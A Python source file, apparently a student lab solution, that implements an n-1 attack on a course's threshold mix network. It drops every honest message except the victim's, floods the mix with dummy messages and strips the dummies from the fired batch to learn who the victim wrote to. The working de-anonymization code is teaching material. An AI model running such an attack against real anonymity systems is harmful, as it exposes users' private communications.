#!/usr/bin/env python3
"""
attack_server.py — N-1 attack server for the Lab 8 threshold mix
=================================================================
The course's proxy.py intercepts every "send" message from the honest
clients and asks this server what to do with it. The attack (Lab 8):

  1. Drop every message that is not from the victim, so the mix's pool only
     ever receives the victim's message.
  2. Once the victim's message has been forwarded, flood the mix with
     threshold - 1 dummy messages of our own, sent directly to the mix.
  3. The mix fires a batch of N messages. We know the bodies of our N - 1
     dummies, so the one message left is the victim's: we learn its recipient.

HTTP endpoints (called by proxy.py):
  POST /message  {"from", "to", "body", "id"}   ->  {"action": "forward" | "drop"}
  POST /batch    {"batch_number", "messages"}   ->  {}  (notification)

Dummies use the mix's own wire format: newline-delimited JSON over a fresh
TCP connection per message, {"type": "send", "from": "_dN", "to": "_dN",
"body": "__dummy_NNNN__<random>__"}, and we read the mix's {"type": "ok"}.

One change from the pseudo-code in the project text: after the flood starts we
keep dropping honest messages until the batch with the victim has fired
(instead of forwarding as soon as the flood starts). Otherwise an honest
message that arrives during the flood can enter the victim's batch, and two
messages would be left after removing the dummies.

Usage:
    python3 attack_server.py --victim alice [--port 8080] [--threshold 5]
                             [--mix-host 127.0.0.1] [--mix-port 9000] [--interval 0.5]
"""

import argparse
import json
import logging
import secrets
import socket
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

logging.basicConfig(
    format="%(asctime)s  [ATTACK]  %(levelname)-7s  %(message)s",
    datefmt="%H:%M:%S",
    level=logging.INFO,
)
log = logging.getLogger("attack")


class Attack:
    def __init__(self, victim, threshold, mix_host, mix_port):
        self.victim = victim
        self.threshold = threshold
        self.mix = (mix_host, mix_port)
        self.lock = threading.Lock()
        self.victim_seen = False
        self.flooded = False
        self.done = False
        self.suppressed = 0
        self.dummy_bodies = set()
        self.victim_seen_at = None

    # -- POST /message ------------------------------------------------------
    def decide(self, message):
        sender = message.get("from")
        with self.lock:
            if self.done:
                return "forward"  # attack complete: let traffic through again
            if sender == self.victim:
                if not self.victim_seen:
                    self.victim_seen = True
                    self.victim_seen_at = time.monotonic()
                    log.info("Victim %r seen (to=%r) — forwarding; flood on next check",
                             sender, message.get("to"))
                return "forward"
            self.suppressed += 1
            log.info("Dropping message from %r (%d suppressed so far)", sender, self.suppressed)
            return "drop"

    # -- periodic check -----------------------------------------------------
    def check(self):
        with self.lock:
            if not self.victim_seen or self.flooded:
                return
            self.flooded = True
            count = self.threshold - 1
            bodies = [f"__dummy_{i:04d}__{secrets.token_hex(4)}__" for i in range(count)]
            self.dummy_bodies.update(bodies)
        log.info("Flooding the mix with %d dummies", count)
        threading.Thread(target=self.flood, args=(bodies,), daemon=True).start()

    def flood(self, bodies):
        for i, body in enumerate(bodies):
            request = {"type": "send", "from": f"_d{i}", "to": f"_d{i}", "body": body}
            try:
                with socket.create_connection(self.mix, timeout=5) as conn:
                    conn.sendall((json.dumps(request) + "\n").encode())
                    reply = conn.makefile("r", encoding="utf-8").readline()
                if json.loads(reply).get("type") != "ok":
                    log.warning("Mix refused dummy %d: %s", i, reply.strip())
            except (OSError, ValueError) as exc:
                log.warning("Dummy %d failed: %s", i, exc)
        log.info("Sent %d dummies", len(bodies))

    # -- POST /batch --------------------------------------------------------
    def batch(self, notification):
        messages = notification.get("messages", [])
        number = notification.get("batch_number")
        with self.lock:
            ours = [m for m in messages if m.get("body") in self.dummy_bodies]
            rest = [m for m in messages if m.get("body") not in self.dummy_bodies]
            if not ours:
                log.info("Batch #%s: %d messages, none of our dummies", number, len(messages))
                return
            if len(rest) == 1 and rest[0].get("from") == self.victim:
                victim = rest[0]
                elapsed = time.monotonic() - self.victim_seen_at
                log.info("Batch #%s: %d messages, %d are our dummies", number, len(messages), len(ours))
                log.info("ATTACK SUCCEEDED: %r -> %r  body=%r  (%.2f s after the victim sent, "
                         "%d honest messages suppressed)",
                         victim["from"], victim["to"], victim.get("body"), elapsed, self.suppressed)
                self.done = True
            else:
                log.info("ATTACK FAILED for batch #%s: %d messages, %d dummies, %d unknown: %s",
                         number, len(messages), len(ours), len(rest),
                         [(m.get("from"), m.get("to")) for m in rest])
                self.done = True


def make_handler(attack):
    class Handler(BaseHTTPRequestHandler):
        def do_POST(self):
            length = int(self.headers.get("Content-Length", 0))
            try:
                payload = json.loads(self.rfile.read(length) or b"{}")
            except ValueError:
                self.send_error(400, "invalid JSON")
                return
            if self.path == "/message":
                response = {"action": attack.decide(payload)}
            elif self.path == "/batch":
                attack.batch(payload)
                response = {}
            else:
                self.send_error(404)
                return
            body = json.dumps(response).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass  # the attack logs its own decisions

    return Handler


def main():
    parser = argparse.ArgumentParser(description="N-1 attack server for the Lab 8 mix")
    parser.add_argument("--victim", required=True, help="name of the sender to isolate")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--threshold", type=int, default=5, help="the mix's batch threshold N")
    parser.add_argument("--mix-host", default="127.0.0.1")
    parser.add_argument("--mix-port", type=int, default=9000)
    parser.add_argument("--interval", type=float, default=0.5, help="seconds between checks")
    args = parser.parse_args()

    attack = Attack(args.victim, args.threshold, args.mix_host, args.mix_port)
    server = ThreadingHTTPServer((args.host, args.port), make_handler(attack))

    def periodic():
        while True:
            time.sleep(args.interval)
            attack.check()

    threading.Thread(target=periodic, daemon=True).start()
    log.info("Attack server on %s:%d — victim=%r, threshold=%d, mix=%s:%d",
             args.host, args.port, args.victim, args.threshold, args.mix_host, args.mix_port)
    server.serve_forever()


if __name__ == "__main__":
    main()
